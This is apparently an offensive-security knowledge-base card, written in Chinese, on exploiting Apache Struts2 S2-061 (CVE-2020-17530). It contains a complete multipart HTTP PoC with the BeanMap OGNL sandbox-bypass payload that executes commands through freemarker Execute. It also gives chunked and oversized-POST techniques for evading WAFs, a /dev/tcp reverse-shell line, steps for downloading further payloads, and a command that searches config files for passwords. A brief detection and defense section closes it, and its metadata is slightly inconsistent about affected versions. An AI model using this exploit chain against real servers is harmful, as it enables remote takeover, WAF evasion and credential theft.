---
id: web-java-framework-struts2-s2-061-beanmap-ognl-rce
title: Struts2 S2-061 二次 OGNL 注入：BeanMap 清空沙箱黑名单 + freemarker Execute 执行命令，chunked/大 POST 绕 WAF
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-061-beanmap-sandbox-bypass-ognl-rce
tags:
- java
- struts2
- ognl
- sandbox-bypass
- rce
- waf-bypass
- chunked
cve:
- CVE-2020-17530
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-18'
verification:
  verified_by: verifier-V881
  verified_at: '2026-11-17T00:57:09+08:00'
  notes: '已对照原文与 01-05 图核对 index.bak 的 <s:a id="%{id}">、multipart id 字段 payload（BeanMap→context→memberAccess→清空 excludedClasses/excludedPackageNames→freemarker Execute）、chunked/大 POST 绕 WAF、反弹 shell 与信息收集；修正 PoC/原理中 #bean.get("macc") 为原文截图与公开 PoC 的 #bean.get("memberAccess")。与既有 S2-062/S2-001/S2-046/OGNL WAF 卡按 CVE、入口与 PoC 不同并列成立，--force 判定成立；原文未给版本区间未设 versions；PoC 未实跑。'
affected_versions: Apache Struts 2.0.0 - 2.5.25（原文8282明确影响版本）
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-061-beanmap-ognl-rce/
draft: false
kb_aliases:
- S2-061
- CVE-2020-17530
- Struts2 BeanMap 沙箱绕过
- freemarker.template.utility.Execute
- index.bak 提示
- chunked-coding-converter 绕 WAF
---

## 一句话结论

Struts2 在 `%{...}` 求值处存在二次 OGNL 注入（S2-061 / CVE-2020-17530）时，通过 `#application["org.apache.tomcat.InstanceManager"]` 与 `ValueStack` 取得 `org.apache.commons.collections.BeanMap`，把 `SecurityMemberAccess` 的 `excludedClasses`/`excludedPackageNames` 替换为空集合，再用 `freemarker.template.utility.Execute` 执行任意命令；目标遗留 `index.bak` 时可直接从源码看到 `<s:a id="%{id}">` 这样的求值点，WAF 起来后可用 chunked 传输编码或超大 POST 包绕过。

## 原理

- **S2-061 的本质**：Struts2 的标签属性（如 `<s:a id="%{id}">`）会对 `%{...}` 内容做 OGNL 求值。S2-061 是继 S2-059 之后对 OGNL 沙箱的又一次绕过：攻击者能把用户输入注入到被求值的属性中，从而执行 OGNL 表达式。
- **沙箱**：Struts2 用 `SecurityMemberAccess` 限制可访问的类/包（`excludedClasses`、`excludedPackageNames`），正常情况下 OGNL 不能直接 `new` 危险类。
- **BeanMap 绕过**：OGNL 上下文里能拿到 Tomcat 的 `InstanceManager` 和 `ValueStack`；用 `InstanceManager.newInstance("org.apache.commons.collections.BeanMap")` 创建 BeanMap，把 `ValueStack` 的 `context` 取出来，再拿到 `context` 中的 `memberAccess`（`SecurityMemberAccess` 实例）；随后用 BeanMap 的 `put("excludedClasses", 空HashSet)` 与 `put("excludedPackageNames", 空HashSet)` 清空黑名单。黑名单清空后，`InstanceManager` 可以实例化任何类。
- **执行链**：实例化 `freemarker.template.utility.Execute`（FreeMarker 的 `?new()` 执行器），把命令放入 `ArrayList` 作为参数，调用 `exec` 即执行系统命令。也可换成 `java.lang.Runtime`/`ProcessBuilder` 等。
- **index.bak 提示**：源码备份文件暴露了 `<title>S2061</title>` 和 `<s:a id="%{id}">SimpleTest</s:a>`，说明 `id` 参数会被 OGNL 求值，是直接入口。
- **WAF 绕过**：防守方加规则后，可用 Burp 的 `chunked-coding-converter` 把请求改为 `Transfer-Encoding: chunked` 分块发送，或构造超大 POST/multipart 包让 WAF 解析与后端不一致，从而绕过基于内容匹配的规则。
- **回连**：命令执行后可反弹 shell；由于 `bash -i >& /dev/tcp/IP/PORT 0>&1` 含特殊字符，可用 runtime-exec-payloads 等工具把命令编码成 Java/OGNL 可安全传输的形式。

## 触发条件

- 目标使用受 S2-061 影响的 Struts2 版本（文章未给出具体版本区间，按 S2-061 公告确认）。
- 存在把用户输入放入 `%{...}` 求值的标签属性/参数（如 `id`），且请求可达。
- 目标 classpath 含 `org.apache.commons.collections.BeanMap` 与 FreeMarker（Struts2 常见依赖）。
- 允许出网或可执行命令；有 WAF 时需具备 chunked/大包绕过条件。

## 利用步骤

1. 识别 Struts2 应用与求值点：目录扫描发现 `index.bak` 等源码备份，观察是否存在 `%{...}` 标签属性；或直接对常见参数（`id`、`name`）做 OGNL 探测。
2. 构造 multipart/form-data 请求，在 `id` 字段放入 S2-061 的 BeanMap 沙箱绕过 payload，先执行 `id`/`whoami` 验证。
3. WAF 拦截时改用 `Transfer-Encoding: chunked`（chunked-coding-converter）或增大 multipart 包体/填充字段再发送。
4. 命令执行成功后反弹 shell：把 `bash -i >& /dev/tcp/IP/PORT 0>&1` 编码后替换 payload 中的命令，或用 certutil/curl 下载后续载荷。
5. 上线后做信息收集：`find / \( -name '*.conf' -o -name '*.xml' \) -exec grep -ir 'password=' {} \; 2>/dev/null` 等。
6. 记录请求包、payload、响应与命令回显作为证据。

## PoC

```http
POST /index.action HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7d1B1aGsV2wcZwF

------WebKitFormBoundary7d1B1aGsV2wcZwF
Content-Disposition: form-data; name="id"

%{(#instancemanager=#application["org.apache.tomcat.InstanceManager"]).(#stack=#attr["com.opensymphony.xwork2.util.ValueStack.ValueStack"]).(#bean=#instancemanager.newInstance("org.apache.commons.collections.BeanMap")).(#bean.setBean(#stack)).(#context=#bean.get("context")).(#bean.setBean(#context)).(#macc=#bean.get("memberAccess")).(#bean.setBean(#macc)).(#emptyset=#instancemanager.newInstance("java.util.HashSet")).(#bean.put("excludedClasses",#emptyset)).(#bean.put("excludedPackageNames",#emptyset)).(#arglist=#instancemanager.newInstance("java.util.ArrayList")).(#arglist.add("id")).(#execute=#instancemanager.newInstance("freemarker.template.utility.Execute")).(#execute.exec(#arglist))}
------WebKitFormBoundary7d1B1aGsV2wcZwF--
```

```bash
# WAF 拦截时的 chunked 发送（Burp chunked-coding-converter 或等价工具）
# 也可用 curl --data-binary 生成大包体/填充 multipart 字段后重放
```

## 变体与关联

- 变体：`BeanMap` 也可替换为其他能修改 `SecurityMemberAccess` 的 Bean；执行类可换 `freemarker.template.utility.Execute`、`java.lang.Runtime`、`ProcessBuilder`。
- 变体：S2-059/S2-062 同样围绕 OGNL 求值与沙箱绕过，payload 结构可互相迁移；S2-045/S2-046 则走 multipart 解析错误。
- 关联：[[web-java-framework-struts2-s2-062-uibean-name-double-ognl-beanmap-sandbox]]（BeanMap 沙箱绕过同族）、[[web-java-framework-struts2-ognl-waf-bypass-dollar-brace-plus-concat]]（OGNL WAF 绕过）、[[web-java-framework-struts2-s2-046-multipart-filename-ognl-rce]]（multipart 入口）。
- 边界：目标升级到修复版本、`excludedClasses` 机制加强、OGNL 求值点不可控、classpath 缺少 BeanMap/FreeMarker 或 WAF 能解析 chunked 并拦截时链断。

## 检测与防御

- 检测：请求参数中出现 `%{`、`#instancemanager`、`BeanMap`、`freemarker.template.utility.Execute`、`excludedClasses` 等特征；异常 chunked 请求与超大 multipart；Web 进程出现 `bash`/`sh` 子进程与反弹连接。
- 防御：升级 Struts2 到不受 S2-061 影响的版本；WAF 对 OGNL 关键字与 chunked 解析做规范化；移除源码备份（`*.bak`）与调试页面；最小化 classpath 中的 BeanMap/FreeMarker 依赖。
- 运营：定期做依赖组件版本排查与源码泄露扫描；对 Web 进程的出站连接做监控。
